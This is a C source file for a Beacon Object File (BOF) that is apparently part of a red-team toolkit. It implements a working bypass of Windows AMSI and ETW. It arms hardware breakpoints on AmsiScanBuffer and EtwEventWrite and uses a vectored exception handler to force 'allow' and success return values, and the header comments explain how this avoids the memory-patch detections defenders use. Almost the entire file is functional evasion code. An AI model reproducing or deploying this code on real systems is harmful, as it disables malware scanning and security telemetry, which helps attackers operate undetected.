/* hwbp-guard.c — ADV-4 hardware-breakpoint AMSI/ETW bypass BOF.
 *
 * The stealthy upgrade over bof-src/telemetry (amsi-patch.c / etw-blind.c). Those
 * overwrite the AmsiScanBuffer / EtwEventWrite *prologue bytes* in amsi.dll /
 * ntdll.dll — loud: the modified region is what detection/sigma/amsi_patch.yml,
 * etw_patch.yml and any memory-integrity / .text-hash scan look for.
 *
 * This BOF leaves those module bytes PRISTINE. Instead it:
 *   1. resolves AmsiScanBuffer + EtwEventWrite,
 *   2. arms an *execute* hardware breakpoint on each via the thread debug
 *      registers (Dr0/Dr1 + Dr7) using Get/SetThreadContext on the current
 *      thread — no page is made writable, no byte is changed,
 *   3. installs a vectored exception handler (VEH). When a guarded function is
 *      entered the CPU raises STATUS_SINGLE_STEP *before the first instruction
 *      runs*; the VEH forces the documented bypass return value and emulates the
 *      function's `ret`, so the real body never executes.
 *
 * Bypass semantics are identical to the byte-patch version:
 *   - AmsiScanBuffer -> RAX = E_INVALIDARG (0x80070057); callers treat a failed
 *     HRESULT as "not scanned / allow" (the canonical AMSI bypass).
 *   - EtwEventWrite  -> RAX = 0 (STATUS_SUCCESS); callers ignore the value.
 *
 * The guard persists in-process after go() returns (the VEH stays registered and
 * the debug registers stay armed on the thread), so subsequent in-process scans
 * from THIS thread are neutralised. Per-thread scope is the headline rest-gap —
 * see README.md.
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

#define E_INVALIDARG 0x80070057ULL

/* Guarded target addresses. Initialised non-zero so they land in .data (not
 * .bss) — the loader relocates .data-backed globals; a real function RIP never
 * equals the 0x1 sentinel, so the VEH is inert until go() fills these in. */
static volatile u64 g_amsi = 1;
static volatile u64 g_etw  = 1;

/* Vectored exception handler. Runs on any exception in the process; we only act
 * on the execute-breakpoints we armed and pass everything else down the chain.
 * MUST NOT call the Beacon API or anything that could fault re-entrantly. */
static long veh_guard(EXCEPTION_POINTERS *info) {
    if (info->ExceptionRecord->ExceptionCode != (DWORD)STATUS_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH; /* 0 */

    CONTEXT *ctx = info->ContextRecord;
    u64 rip = ctx->Rip;

    if (rip == g_amsi || rip == g_etw) {
        /* Force the bypass return value, then emulate `ret`:
         *   RAX  = bypass value
         *   RIP  = *RSP   (the caller's return address)
         *   RSP += 8      (pop it)
         * so the guarded function body never executes and control returns to the
         * caller exactly as if the function had run and returned our value. */
        ctx->Rax = (rip == g_amsi) ? E_INVALIDARG : 0ULL;
        u64 *sp  = (u64 *)ctx->Rsp;
        ctx->Rip = sp[0];
        ctx->Rsp = ctx->Rsp + 8;
        ctx->Dr6 = 0; /* clear the debug-status hit bits */
        return -1;    /* EXCEPTION_CONTINUE_EXECUTION */
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

static void zero(u8 *p, int n) { for (int i = 0; i < n; i++) p[i] = 0; }

/* Arm execute HWBPs for the requested addresses on the current thread.
 * amsiAddr / etwAddr may be 0 to leave that slot unused. */
static BOOL arm_hwbp(u64 amsiAddr, u64 etwAddr) {
    CONTEXT ctx;
    zero((u8 *)&ctx, sizeof(ctx));
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    HANDLE th = KERNEL32$GetCurrentThread();
    if (!KERNEL32$GetThreadContext(th, &ctx))
        return 0;

    u64 dr7 = ctx.Dr7;
    if (amsiAddr) { ctx.Dr0 = amsiAddr; dr7 |= (1ULL << 0); } /* L0 enable, Dr0 */
    if (etwAddr)  { ctx.Dr1 = etwAddr;  dr7 |= (1ULL << 2); } /* L1 enable, Dr1 */
    /* Condition/length bits (16..23) stay 0 => execute breakpoint, 1-byte. */
    ctx.Dr7 = dr7;
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;

    return KERNEL32$SetThreadContext(th, &ctx);
}

void go(char *args, int len) {
    /* Optional selector: 1 = AMSI only, 2 = ETW only, else (0/absent) = both. */
    int sel = 0;
    if (args && len > 0) {
        datap parser;
        BeaconDataParse(&parser, args, len);
        sel = BeaconDataInt(&parser);
    }
    int wantAmsi = (sel == 0 || sel == 1);
    int wantEtw  = (sel == 0 || sel == 2);

    u64 amsiAddr = 0, etwAddr = 0;

    if (wantAmsi) {
        HMODULE amsi = KERNEL32$GetModuleHandleA("amsi.dll");
        if (!amsi) amsi = KERNEL32$LoadLibraryA("amsi.dll");
        if (!amsi) {
            BeaconPrintf(CALLBACK_ERROR, "amsi.dll not present in process");
        } else {
            amsiAddr = (u64)KERNEL32$GetProcAddress(amsi, "AmsiScanBuffer");
            if (!amsiAddr)
                BeaconPrintf(CALLBACK_ERROR, "AmsiScanBuffer not found");
        }
    }

    if (wantEtw) {
        HMODULE ntdll = KERNEL32$GetModuleHandleA("ntdll.dll");
        if (!ntdll) {
            BeaconPrintf(CALLBACK_ERROR, "ntdll.dll handle unavailable");
        } else {
            etwAddr = (u64)KERNEL32$GetProcAddress(ntdll, "EtwEventWrite");
            if (!etwAddr)
                BeaconPrintf(CALLBACK_ERROR, "EtwEventWrite not found");
        }
    }

    if (!amsiAddr && !etwAddr) {
        BeaconPrintf(CALLBACK_ERROR, "no targets resolved; nothing armed");
        return;
    }

    /* Publish targets for the VEH BEFORE the handler can ever fire. */
    g_amsi = amsiAddr ? amsiAddr : 1;
    g_etw  = etwAddr  ? etwAddr  : 1;

    if (!KERNEL32$AddVectoredExceptionHandler(1, (PVEH)veh_guard)) {
        BeaconPrintf(CALLBACK_ERROR, "AddVectoredExceptionHandler failed");
        return;
    }

    if (!arm_hwbp(amsiAddr, etwAddr)) {
        BeaconPrintf(CALLBACK_ERROR, "SetThreadContext failed (err=%lu)",
                     KERNEL32$GetLastError());
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT,
        "HWBP guard armed on current thread (amsi=%p etw=%p) — module bytes untouched",
        (void *)amsiAddr, (void *)etwAddr);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
